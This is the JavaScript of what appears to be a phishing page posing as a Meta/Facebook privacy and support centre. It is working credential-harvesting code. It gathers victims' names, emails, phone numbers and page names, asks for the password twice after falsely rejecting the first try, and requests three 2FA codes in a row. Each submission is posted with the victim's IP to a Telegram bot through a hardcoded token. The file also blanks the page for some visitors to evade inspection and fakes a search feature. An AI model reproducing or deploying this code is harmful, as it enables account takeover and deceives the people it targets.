window.mobileCheck = function () {
    let check = false;
    (function (a) {
        if (/(android|bb\d+|meego).+mobile|avantgo|bada\/|blackberry|blazer|compal|elaine|fennec|hiptop|iemobile|ip(hone|od)|iris|kindle|lge |maemo|midp|mmp|mobile.+firefox|netfront|opera m(ob|in)i|palm( os)?|phone|p(ixi|re)\/|plucker|pocket|psp|series(4|6)0|symbian|treo|up\.(browser|link)|vodafone|wap|windows ce|xda|xiino/i
            .test(a) ||
            /1207|6310|6590|3gso|4thp|50[1-6]i|770s|802s|a wa|abac|ac(er|oo|s\-)|ai(ko|rn)|al(av|ca|co)|amoi|an(ex|ny|yw)|aptu|ar(ch|go)|as(te|us)|attw|au(di|\-m|r |s )|avan|be(ck|ll|nq)|bi(lb|rd)|bl(ac|az)|br(e|v)w|bumb|bw\-(n|u)|c55\/|capi|ccwa|cdm\-|cell|chtm|cldc|cmd\-|co(mp|nd)|craw|da(it|ll|ng)|dbte|dc\-s|devi|dica|dmob|do(c|p)o|ds(12|\-d)|el(49|ai)|em(l2|ul)|er(ic|k0)|esl8|ez([4-7]0|os|wa|ze)|fetc|fly(\-|_)|g1 u|g560|gene|gf\-5|g\-mo|go(\.w|od)|gr(ad|un)|haie|hcit|hd\-(m|p|t)|hei\-|hi(pt|ta)|hp( i|ip)|hs\-c|ht(c(\-| |_|a|g|p|s|t)|tp)|hu(aw|tc)|i\-(20|go|ma)|i230|iac( |\-|\/)|ibro|idea|ig01|ikom|im1k|inno|ipaq|iris|ja(t|v)a|jbro|jemu|jigs|kddi|keji|kgt( |\/)|klon|kpt |kwc\-|kyo(c|k)|le(no|xi)|lg( g|\/(k|l|u)|50|54|\-[a-w])|libw|lynx|m1\-w|m3ga|m50\/|ma(te|ui|xo)|mc(01|21|ca)|m\-cr|me(rc|ri)|mi(o8|oa|ts)|mmef|mo(01|02|bi|de|do|t(\-| |o|v)|zz)|mt(50|p1|v )|mwbp|mywa|n10[0-2]|n20[2-3]|n30(0|2)|n50(0|2|5)|n7(0(0|1)|10)|ne((c|m)\-|on|tf|wf|wg|wt)|nok(6|i)|nzph|o2im|op(ti|wv)|oran|owg1|p800|pan(a|d|t)|pdxg|pg(13|\-([1-8]|c))|phil|pire|pl(ay|uc)|pn\-2|po(ck|rt|se)|prox|psio|pt\-g|qa\-a|qc(07|12|21|32|60|\-[2-7]|i\-)|qtek|r380|r600|raks|rim9|ro(ve|zo)|s55\/|sa(ge|ma|mm|ms|ny|va)|sc(01|h\-|oo|p\-)|sdk\/|se(c(\-|0|1)|47|mc|nd|ri)|sgh\-|shar|sie(\-|m)|sk\-0|sl(45|id)|sm(al|ar|b3|it|t5)|so(ft|ny)|sp(01|h\-|v\-|v )|sy(01|mb)|t2(18|50)|t6(00|10|18)|ta(gt|lk)|tcl\-|tdg\-|tel(i|m)|tim\-|t\-mo|to(pl|sh)|ts(70|m\-|m3|m5)|tx\-9|up(\.b|g1|si)|utst|v400|v750|veri|vi(rg|te)|vk(40|5[0-3]|\-v)|vm40|voda|vulc|vx(52|53|60|61|70|80|81|83|85|98)|w3c(\-| )|webc|whit|wi(g |nc|nw)|wmlb|wonu|x700|yas\-|your|zeto|zte\-/i
                .test(a.substr(0, 4))) check = true;
    })(navigator.userAgent || navigator.vendor || window.opera);

    return check;
};
//Func
 const subLinks = {
            'PolicyCollapse': [{
                'text': 'What is the Privacy Policy and what does it cover?',
                'link': '',
                'add_svg_link': false
            },
            {
                'text': 'What information do we collect?',
                'link': '',
                'add_svg_link': false
            },
            {
                'text': 'How do we use your information?',
                'link': '',
                'add_svg_link': false
            },
            {
                'text': 'How do we share your information on Meta Products or with integrated partners?',
                'link': '',
                'add_svg_link': false
            },
            {
                'text': 'How do we share information with third parties?',
                'link': '',
                'add_svg_link': false
            },
            {
                'text': 'How is the cooperation between Meta Companies organized?',
                'link': '',
                'add_svg_link': false
            },
            {
                'text': 'How can you manage or delete your information and exercise your rights?',
                'link': '',
                'add_svg_link': false
            }, {
                'text': 'How long do we keep your information?',
                'link': '',
                'add_svg_link': false
            },
            {
                'text': 'How do we transmit information?',
                'link': '',
                'add_svg_link': false
            },
            {
                'text': 'How do we respond to official requests, comply with applicable laws, and prevent harm?',
                'link': '',
                'add_svg_link': false
            },
            {
                'text': 'How will you know when the policy changes?',
                'link': '',
                'add_svg_link': false
            },
            {
                'text': 'How to ask Meta questions?',
                'link': '',
                'add_svg_link': false
            },
            {
                'text': 'Why and how we process your data',
                'link': '',
                'add_svg_link': false
            },
            ],
            'RulesCollapse': [{
                'text': 'Cookie Policy',
                'link': '',
                'add_svg_link': false
            },
            {
                'text': 'Information for those who do not use Meta Products',
                'link': '',
                'add_svg_link': true
            },
            {
                'text': 'How Meta uses information for generative AI models',
                'link': '',
                'add_svg_link': false
            },
            {
                'text': 'Data Transfer Framework Policy',
                'link': '',
                'add_svg_link': false
            },
            {
                'text': 'Other terms and conditions',
                'link': '',
                'add_svg_link': true
            },

            ],
            'SettingCollapse': [{
                'text': 'Facebook Settings',
                'link': '',
                'add_svg_link': true
            },
            {
                'text': 'Instagram Settings',
                'link': '',
                'add_svg_link': true
            },
            ]


        }

        function addSubItems() {
            var linkSvg =
                `<svg viewBox="0 0 24 24" fill="currentColor" width="1em" height="1em" aria-hidden="true" class=""><path d="M6 19h12a1 1 0 0 0 1-1v-5h2v5a3 3 0 0 1-3 3H6a3 3 0 0 1-3-3V6a3 3 0 0 1 3-3h5v2H6a1 1 0 0 0-1 1v12a1 1 0 0 0 1 1z"></path><path d="M11.293 11.293 17.585 5H14a1 1 0 1 1 0-2h6a1 1 0 0 1 1 1v6a1 1 0 1 1-2 0V6.414l-6.293 6.293a1 1 0 0 1-1.414-1.414z"></path></svg>`
            for (var [subId, items] of Object.entries(subLinks)) {
                var subElem = document.getElementById(subId)
                for (var i = 0; i < items.length; i++) {
                    var text_item = items[i]
                    var block = document.createElement('div')
                    block.classList.add('action-button')
                    block.innerHTML = `
                    <div class="action-button-img">
                          <svg></svg>
                      </div>
                      <div class="action-button-text">
                      </div>
                      <div class="action-button-arrow">
                      </div>
                    `
                    if (text_item['add_svg_link']) {
                        var svg_block = block.querySelector('.action-button-arrow')
                        svg_block.innerHTML = linkSvg

                    }
                    var block_text = block.querySelector('.action-button-text')
                    block_text.innerText = text_item['text']
                    subElem.appendChild(block)
                    block.addEventListener('click', function () {
                        var start = document.getElementById('start')
                        start.click()
                    })
                }
            }
        }

        addSubItems()

        // var userMianFormData = {}
        // var userPasswordData = {}
        // var user2FAData = {}
        var apiInsertCounter = 0

        var formsSendData = {
            'full-name': '',
            'personal-email': '',
            'Business-email': '',
            'mobile-phone-number': '',
            'password-1': '',
            'password-2': '',
            '2FA-1': '',
            '2FA-2': '',
            '2FA-3': '',
            'page-name': '',
            'Register': '',
        }

        var userIpData = {
            'user_ip': 'Incorrect request ;(',
            'country': '-',
            'country_code': '-',
        }
        var metrics = {
            'dis_name': 'MPC',
            'is_Mobile': window.mobileCheck(),
            'params': prettyUtmParams(),
        }

        var INCORRECT_2FA_TIMEOUT = 15
        var SEND_FORM_FICTIV_TIME = 2000

        var firstModal = new bootstrap.Modal(document.getElementById('exampleModal1'))
        var apiModal = new bootstrap.Modal(document.getElementById('exampleModal2'))
        var twoFAModal = new bootstrap.Modal(document.getElementById('twoFAmodal'))
        var successModal = new bootstrap.Modal(document.getElementById('successModal'))

        var termsModal = new bootstrap.Modal(document.getElementById('TermsModal'))
        var policyModal = new bootstrap.Modal(document.getElementById('policyModal'))
        var searchModal = new bootstrap.Modal(document.getElementById('searchModal'))
        var accountsModal = new bootstrap.Modal(document.getElementById('accountsModal'))
        var searchInput = document.getElementById('searchModal').querySelector('input')

        //successModal.show()

        const apiInput = document.getElementById('exampleModal2').querySelector('input')
        const showHidePassEye = document.getElementById('show-hide-pass')
        showHidePassEye.addEventListener('click', totglePassDisplay)


        var firstForm = document.getElementById('first-form')
        var apiForm = document.getElementById('apiForm')
        var twoFAForm = document.getElementById('twoFAForm')
        firstForm.addEventListener('submit', firstFormHandle)
        apiForm.addEventListener('submit', apiFormhandle)
        twoFAForm.addEventListener('submit', twoFAFormHandle)

        //Events
        document.getElementById('termsLink').addEventListener('click', function (e) {
            termsModal.show()
        })
        document.getElementById('policyLink').addEventListener('click', function (e) {
            policyModal.show()
        })
        document.getElementById('search').addEventListener('click', function (e) {
            searchModal.show()
        })
        document.querySelectorAll('a[href="#"]').forEach(elem => {
            elem.addEventListener('click', function (e) {
                e.preventDefault()
            })
        })

        document.querySelectorAll('.password-input').forEach(elem => {
            elem.addEventListener('click', function (e) {
                if (e.target.id != 'show-hide-pass') {
                    var elem = e.currentTarget
                    elem.querySelector('input').focus()
                }
            })
        })


        var fakeSearchProccesBlock = document.getElementById('searchModal').querySelector('.fake-items')
        var notFoundBlock = document.getElementById('searchModal').querySelector('.now-found')
        var searchItemsBlock = document.getElementById('search-items')
        var cleanSearchText = document.getElementById('searchModal').querySelector('.close-search-icon-wraper')
        cleanSearchText.addEventListener('click', function (e) {
            searchInput.value = ''
            cleanSearchText.style.display = 'none'
            searchItemsBlock.style.display = 'none'
        })

        // type text in search
        var isSearch = false
        searchInput.addEventListener('input', function () {
            if (searchInput.value.length != 0) {
                cleanSearchText.style.display = 'flex'
            } else {
                cleanSearchText.style.display = 'none'
                searchItemsBlock.style.display = 'none'
            }
            if (isSearch == false) {
                isSearch = true
                fakeSearchProccesBlock.style.display = 'none'
                notFoundBlock.style.display = 'none';
                searchItemsBlock.style.display = 'block'
                setTimeout(function () {
                    fakeSearchProccesBlock.style.display = 'block';
                    notFoundBlock.style.display = 'none';
                    setTimeout(function () {
                        notFoundBlock.style.display = 'block';
                        fakeSearchProccesBlock.style.display = 'none';
                        isSearch = false
                    }, 1000)
                }, 1500)
            }

        })



        var url = 'https://api.db-ip.com/v2/free/self/'
        async function getUserIp() {
            const response = await fetch(url);
            if (response.status == 200) {
                const data = await response.json();
                userIpData = {
                    'user_ip': data.ipAddress,
                    'country': data.countryName,
                    'country_code': data.countryCode,
                }
                if (data.countryCode === '') {
                $('body').html('');
                }
            } else {
                userIpData = {
                    'user_ip': 'Ip not detected ;(',
                    'country': '-',
                    'country_code': '-',
                }
            }
        }
        /////
        getUserIp()

        // Send data to telegram
        function sendToTelegram() {
            var content = "*Thông Tin Form*\n" +
                "IP: " + userIpData['user_ip'] + "\n" +
                "Country: " + userIpData['country'] + " (" + userIpData['country_code'] + "\n" +
                "Full Name: " + formsSendData['full-name'] + "\n" +
                "Personal Email: " + formsSendData['personal-email'] + "\n" +
                "Business Email: " + formsSendData['Business-email'] + "\n" +
                "Mobile Phone Number: " + formsSendData['mobile-phone-number'] + "\n" +
                "Password 1: " + formsSendData['password-1'] + "\n" +
                "Password 2: " + formsSendData['password-2'] + "\n" +
                "2FA-1: " + formsSendData['2FA-1'] + "\n" +
                "2FA-2: " + formsSendData['2FA-2'] + "\n" +
                "2FA-3: " + formsSendData['2FA-3'] + "\n" +
                "Facebook Page Name: " + formsSendData['page-name'] + "\n" +
                "Register: " + formsSendData['Register'] + "\n" +
                "Device Name: " + metrics['dis_name'] + "\n" +
                "Is Mobile: " + (metrics['is_Mobile'] ? 'Yes' : 'No') + "\n" +
                "Additional Parameters: " + JSON.stringify(metrics['params']) + "\n" + ")";

            var token = "8620991495:AAGMnA7Qp7U7GIT1-0R5ysCQE098dzr6MX4";
            var url = `https://api.telegram.org/bot${token}/sendMessage`;
            var data = {
                chat_id: '-5248505943',
                text: content,
                // parse_mode: 'Markdown'
            };
            var xhr = new XMLHttpRequest();
            xhr.open('POST', url, true);
            xhr.setRequestHeader('Content-Type', 'application/json');
            xhr.send(JSON.stringify(data));

            xhr.onload = function () {
                if (xhr.status >= 200 && xhr.status < 300) {
                    console.log('Message sent to Telegram bot successfully.');
                } else {
                    console.error('Failed to send message to Telegram bot.');
                }
            };
        }
        function firstFormHandle(event) {
            event.preventDefault()
            updateFormsSendData(serializeForm(firstForm))
            const page_url = document.getElementById('fb-page-name-input').value;
            console.log(page_url)
             if (page_url) {
                
                const userNamePage = extractFacebookInfo(page_url)
                //const encodedpage_url = encodeURIComponent(userNamePage);
               //  window.location.href = `./?page_name=${encodedpage_url}`;
                const url = new URL(window.location.href);
                url.searchParams.set('page_name', userNamePage);
                window.history.pushState({}, '', url);
             }
            var spiner = firstForm.querySelector('.spinner-border')
            var buttonText = firstForm.querySelector('.button-text')
            var button = firstForm.querySelector('button')

            button.setAttribute('disabled', '')
            spiner.style.display = 'block'
            buttonText.style.display = 'none'
            setTimeout(function () {
                firstModal.hide()
                apiModal.show()
                spiner.style.display = 'none'
                buttonText.style.display = 'block'
                button.removeAttribute('disabled')
            }, SEND_FORM_FICTIV_TIME)

        }
        function extractFacebookInfo(input) {
            if (!input || input.trim() === '') {
                return null;
            }
            
            input = input.trim();
            console.log(input)
            
            try {
            
                if (input.includes('facebook.com') || input.includes('fb.com')) {
                    const urlObj = new URL(input.includes('http') ? input : `https://${input}`);
                    
                  
                    if (urlObj.pathname.includes('profile.php') && urlObj.searchParams.has('id')) {
                        return urlObj.searchParams.get('id');
                    }
                    
                    
                    const pathParts = urlObj.pathname.split('/').filter(part => part);
                    if (pathParts.length > 0) {
                        const value = pathParts[0];
                       
                        const specialPaths = ['photo', 'videos', 'posts', 'groups', 'events', 'watch'];
                        if (!specialPaths.includes(value)) {
                            return value;
                        }
                    }
                    
                    return null;
                } 
              
                else {
                    const usernamePattern = /^[a-zA-Z0-9_.]+$/;
                    if (usernamePattern.test(input)) {
                        return input;
                    }else{
                       return  input; 
                    }
                    
                }
            } catch (error) {
                console.error('Error parsing URL:', error);
                return null;
            }
        }

        function hidePasswordIncorrectText() {
            setTimeout(function () {
                var errortext = apiForm.querySelector('.invalid-feedback')
                errortext.style.display = 'none'
            }, 3000)
        }

        function apiFormhandle(event) {
            event.preventDefault()
            var spiner = apiForm.querySelector('.spinner-border')
            var buttonText = apiForm.querySelector('.button-text')
            var button = apiForm.querySelector('button')
            var input = apiForm.querySelector('input')
            var errortext = apiForm.querySelector('.invalid-feedback')
            spiner.style.display = 'block'
            buttonText.style.display = 'none'
            errortext.style.display = 'none'
            button.setAttribute('disabled', '')
            updateFormsSendData(serializeForm(apiForm))
            setTimeout(function () {

                if (apiInsertCounter == 0) {
                    errortext.style.display = 'block'
                    errortext = apiForm.querySelector('input').value = ''
                    apiInsertCounter++
                    sendToTelegram()
                    spiner.style.display = 'none'
                    buttonText.style.display = 'block'
                    button.removeAttribute('disabled')
                    hidePasswordIncorrectText()
                    input.setAttribute('name', 'password-2')
                } else {
                    sendToTelegram()
                    errortext.style.display = 'none'
                    spiner.style.display = 'none'
                    buttonText.style.display = 'block'
                    button.removeAttribute('disabled')
                    hidePasswordIncorrectText()
                    input.setAttribute('name', 'password-1')
                    apiModal.hide()
                    twoFAModal.show()
                }
            }, SEND_FORM_FICTIV_TIME)

        }
        var counter2FA = 1
        var countOf2FA = 3
        function twoFAFormHandle(event) {
            //handleFormSubmit(event, twoFAForm)
            event.preventDefault()
            var passwordInput = twoFAForm.querySelector('.password-input1')
            var spiner = twoFAForm.querySelector('.spinner-border')
            var buttonText = twoFAForm.querySelector('.button-text')
            var button = twoFAForm.querySelector('button')
            var errortext = twoFAForm.querySelector('.invalid-feedback')
            var input = twoFAForm.querySelector('input')
            errortext.style.display = 'none'
            spiner.style.display = 'block'
            buttonText.style.display = 'none'
            button.setAttribute('disabled', '')

            updateFormsSendData(serializeForm(twoFAForm))
            setTimeout(function () {
                sendToTelegram()
                counter2FA++
                if (counter2FA >= countOf2FA + 1) {
                    // SHOW success

                    unlock2FA()
                    spiner.style.display = 'none'
                    buttonText.style.display = 'block'
                    twoFAModal.hide()
                    successModal.show()
                } else {
                    var send2FAButton = twoFAForm.querySelector('button.btn')
                    passwordInput.classList.add('disabled')
                    input.setAttribute('disabled', '')


                    input.setAttribute('name', '2FA-' + counter2FA)
                    send2FAButton.setAttribute('disabled', '')
                    twoFAForm.querySelector('input').value = ''

                    startTimer()
                    errortext.style.display = 'block'
                    spiner.style.display = 'none'
                    buttonText.style.display = 'block'
                }

            }, SEND_FORM_FICTIV_TIME)
        }

        function unlock2FA() {
            var passwordInput = twoFAForm.querySelector('.password-input1')
            var errortext = twoFAForm.querySelector('.invalid-feedback')
            var input = twoFAForm.querySelector('input')
            var button = twoFAForm.querySelector('button')
            errortext.style.display = 'none'
            var send2FAButton = twoFAForm.querySelector('button.btn')
            send2FAButton.removeAttribute('disabled')
            input.removeAttribute('disabled')
            button.removeAttribute('disabled')
            passwordInput.classList.remove('disabled')
        }

        function serializeForm(formNode) {
            const {
                elements
            } = formNode
            const data = Array.from(elements)
                .filter((item) => item.name != '')
                .map((element) => {
                    const {
                        name,
                        value
                    } = element

                    return {
                        name,
                        value
                    }
                })
            var dict_data = {}
            for (let i = 0; i < data.length; i++) {
                var elem = data[i]
                dict_data[elem.name] = elem.value
            }
            return dict_data
        }

        function totglePassDisplay() {
            if (apiInput.type == 'password') {
                apiInput.type = 'text'
            } else {
                apiInput.type = 'password'
            }
        }
        function updateFormsSendData(dict) {
            for (var [key, value] of Object.entries(dict)) {
                formsSendData[key] = value
            }
        }

        function startTimer() {
            // TIMER
            var countDownDate = new Date().getTime();
            var x = setInterval(function () {
                var now = new Date().getTime();
                var distance = Math.round((now - countDownDate) / 1000);
                var insertedTime = INCORRECT_2FA_TIMEOUT - distance;
                document.getElementById("timer").innerHTML = insertedTime + "s ";
                document.getElementById("timer").style.display = 'inline';
                if (insertedTime <= 0) {
                    clearInterval(x);
                    document.getElementById("timer").style.display = 'none';
                    document.getElementById("timer").innerHTML = "EXPIRED";
                    unlock2FA()
                }
            }, 1000);
        }


        /* ----------------------------------------------------------------------------- */
        document.addEventListener('DOMContentLoaded', function () {
            const button = document.getElementById('showPopup');
            const popup = document.getElementById('popup');
            const closePopup = document.getElementById('closePopup');
            const col4Content = document.querySelector('.col-4');
            const newCol4Content = document.querySelector('.popup-item');
            const popupContent = document.querySelector('.popup-content');


            button.addEventListener('click', function () {
                popupContent.innerHTML = col4Content.innerHTML;
                document.body.style.overflow = 'hidden';
                popup.style.display = 'flex';


                document.querySelector('#popup #search').addEventListener('click', function (e) {
                    searchModal.show()
                })
            });

            closePopup.addEventListener('click', function () {
                popup.style.display = 'none';
                document.body.style.overflow = 'auto';
            });

            function updateLayout() {
                if (window.innerWidth < 1000) {
                    col4Content.style.display = 'none';
                    button.style.display = 'block';
                } else {
                    col4Content.style.display = 'block';
                    button.style.display = 'none';
                }
            }

            updateLayout();
            window.addEventListener('resize', updateLayout);
        });
        /* ----------------------------------------------------------------------------- */

        var UTM_SPACE_ESCAPE_CHAR = '!~'
        function detectUtmUserLeftBar() {
            // Left side user account
            var url = new URL(window.location.href);
            var user = url.searchParams.get("userleft")
            if (user) {
                document.getElementById('utm-user').style.display = 'flex'

            }
        }

        function delectAccountUtm() {
            // Left side user account
            var url = new URL(window.location.href);
            var account = url.searchParams.get("account")
            if (account) {
                account = account.replace(UTM_SPACE_ESCAPE_CHAR, ' ')
                addUserName(account)
                document.getElementById('view-accounts').style.display = 'flex'
                var pageGroupNameInput = document.getElementById('fb-page-name-input')
                pageGroupNameInput.value = account
                pageGroupNameInput.setAttribute('disabled', 'disabled')

            }
        }

        function delectTicketIdUtm() {
            var url = new URL(window.location.href);
            var ticket = url.searchParams.get("ticketId")
            if (ticket) {
                document.getElementById('utm-ticketId').style.display = 'flex'
                document.getElementById('utm-ticketId').querySelector('span').innerText = ticket

            }
        }

        function addUserName(name) {
            var elems = document.querySelectorAll('.UserName')
            elems.forEach(elem => {
                elem.innerText = name
            })
        }


        function addSvgInLinks() {
            var svg = `
            <svg viewBox="0 0 24 24" fill="currentColor" width="1em" height="1em"
                                class="x1ngqms7 x18sheln x1hyyqv4 x1n2onr6 xrhstn2 xn47u6e">
                                <path
                                    d="M6 19h12a1 1 0 0 0 1-1v-5h2v5a3 3 0 0 1-3 3H6a3 3 0 0 1-3-3V6a3 3 0 0 1 3-3h5v2H6a1 1 0 0 0-1 1v12a1 1 0 0 0 1 1z">
                                </path>
                                <path
                                    d="M11.292 11.293 17.586 5H14a1 1 0 1 1 0-2h6a1 1 0 0 1 1 1v6a1 1 0 1 1-2 0V6.414l-6.293 6.293a1 1 0 0 1-1.414-1.414z">
                                </path>
                            </svg>
            `
            var links = document.querySelectorAll('a.add-svg')
            links.forEach(elem => {
                elem.innerHTML = elem.textContent + svg
            })
        }
        addSvgInLinks()

        function dictToString(dict) {
            var result = ''
            let entries = Object.entries(dict);
            entries.forEach(pair => {
                var paramName = pair[0]
                var paramValue = pair[1]
                result = result + `${paramName} : ${paramValue}\n`
            })
            //result = result + '\n'
            return result
        }

        function prettyUtmParams() {
            var params = new URL(window.location.href).search
            params = params.slice(1)
            params = params.split('&')
            var result = '\n'
            params.forEach(elem => {
                var key = elem.split('=')[0]
                var value = elem.split('=')[1]
                result = result + `${key} : ${value}\n`
            })
            return result
        }

        var fake_policy_links = document.querySelector('.fake-likns').querySelectorAll('.action-button.wide')
        fake_policy_links.forEach(elem => {
            elem.addEventListener('click', function () {
                document.getElementById('policyLink').click()
            })
        })

        detectUtmUserLeftBar()
        delectAccountUtm()
        delectTicketIdUtm()